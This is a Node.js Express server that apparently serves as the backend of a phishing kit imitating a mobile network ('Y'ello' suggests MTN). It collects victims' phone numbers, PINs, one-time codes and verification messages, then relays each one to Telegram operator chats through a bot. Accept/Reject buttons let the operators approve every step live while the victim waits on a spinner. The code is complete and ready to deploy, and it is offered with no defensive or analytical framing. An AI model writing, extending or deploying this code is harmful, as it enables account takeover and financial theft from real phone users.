const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = process.env.BOT_TOKEN || "";
// Supports one chat ID or multiple comma-separated chat IDs in Render env vars
const CHAT_IDS = (process.env.CHAT_ID || "")
  .split(",")
  .map((id) => id.trim())
  .filter(Boolean);

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

// In-memory session store: { [sessionId]: { step, status, data, updatedAt } }
const sessions = new Map();

async function callTelegram(method, body) {
  if (!BOT_TOKEN) {
    console.warn("BOT_TOKEN is not set.");
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  return res.json();
}

async function sendApprovalCard(sessionId, step, text) {
  const replyMarkup = {
    inline_keyboard: [
      [
        { text: "✅ Accept", callback_data: `accept:${sessionId}:${step}` },
        { text: "❌ Reject", callback_data: `reject:${sessionId}:${step}` },
      ],
    ],
  };

  for (const chatId of CHAT_IDS) {
    await callTelegram("sendMessage", {
      chat_id: chatId,
      text,
      reply_markup: replyMarkup,
    });
  }
}

// Frontend submits each step here
app.post("/api/submit", async (req, res) => {
  const {
    sessionId,
    step,
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    telegramFormatted,
  } = req.body || {};

  if (!sessionId || !step) {
    return res.status(400).json({ ok: false, error: "Missing sessionId or step" });
  }

  const existing = sessions.get(sessionId) || {};
  sessions.set(sessionId, {
    ...existing,
    sessionId,
    step,
    status: "pending",
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    updatedAt: Date.now(),
  });

  let messageText = telegramFormatted;
  if (!messageText) {
    if (step === "payment_details") {
      messageText = `📦 ${plan} (${data}) - ${price}\n📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "yello_message") {
      messageText = `📞 ${phone}\n💬 ${verificationMessage}`;
    } else if (step === "details_confirmation") {
      messageText = `📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "otp_verification") {
      messageText = `📞 ${phone}\n🔐 ${pin}\n🔢 ${otp}`;
    } else {
      messageText = `📞 ${phone || "N/A"} | Step: ${step}`;
    }
  }

  // payment_details advances straight to Y'ello message or can also be reviewed;
  // yello_message, details_confirmation, and otp_verification wait for Accept/Reject
  if (["yello_message", "details_confirmation", "otp_verification"].includes(step)) {
    await sendApprovalCard(sessionId, step, messageText);
  } else {
    for (const chatId of CHAT_IDS) {
      await callTelegram("sendMessage", {
        chat_id: chatId,
        text: messageText,
      });
    }
  }

  return res.json({ ok: true, sessionId, step, status: "pending" });
});

// Frontend polls this endpoint while showing the "Please wait..." spinner
app.get("/api/status", (req, res) => {
  const { sessionId, step } = req.query;
  const session = sessions.get(sessionId);

  if (!session) {
    return res.json({ ok: true, status: "pending" });
  }

  if (step && session.step !== step) {
    return res.json({ ok: true, status: "pending" });
  }

  return res.json({
    ok: true,
    status: session.status, // "pending" | "accepted" | "rejected"
    step: session.step,
  });
});

// Telegram webhook for Accept / Reject button clicks
app.post("/telegram/webhook", async (req, res) => {
  const callback = req.body?.callback_query;
  if (callback && callback.data) {
    const [action, sessionId, step] = callback.data.split(":");
    const session = sessions.get(sessionId);

    if (session && session.step === step) {
      session.status = action === "accept" ? "accepted" : "rejected";
      session.updatedAt = Date.now();
      sessions.set(sessionId, session);
    }

    const label = action === "accept" ? "✅ ACCEPTED" : "❌ REJECTED";
    await callTelegram("answerCallbackQuery", {
      callback_query_id: callback.id,
      text: `Marked as ${label}`,
    });

    if (callback.message) {
      await callTelegram("editMessageText", {
        chat_id: callback.message.chat.id,
        message_id: callback.message.message_id,
        text: `${callback.message.text}\n\n${label}`,
      });
    }
  }

  res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
